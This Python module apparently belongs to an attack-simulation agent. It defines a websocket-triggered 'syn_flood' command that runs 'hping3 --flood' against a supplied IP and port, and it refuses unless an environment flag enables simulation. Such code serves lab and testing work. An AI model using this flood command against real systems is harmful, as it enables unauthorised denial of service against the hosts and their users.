import os
import subprocess
from .base import BaseCommand


class SynFloodCommand(BaseCommand):
    name = "syn_flood"

    async def execute(self, params, websocket):
        # Công tắc mô phỏng tấn công, mặc định TẮT. Khi tắt, Agent BỎ QUA lệnh
        # syn_flood (không chạy hping3) — phòng thủ nhiều lớp kể cả khi lệnh lọt tới.
        if os.getenv("LARP_ATTACK_SIM", "0") != "1":
            return {"status": "refused",
                    "message": "Mô phỏng tấn công đang tắt trên Agent (LARP_ATTACK_SIM != 1)."}
        target_ip = params.get("target_ip")
        target_port = str(params.get("target_port", "80"))
        duration = int(params.get("duration", 10))
        if not target_ip:
            return {"status": "error", "message": "Missing target_ip"}
        subprocess.run(["timeout", str(duration), "hping3", "-S", "--flood", "-p", target_port, target_ip], check=False)
        return {"status": "success"}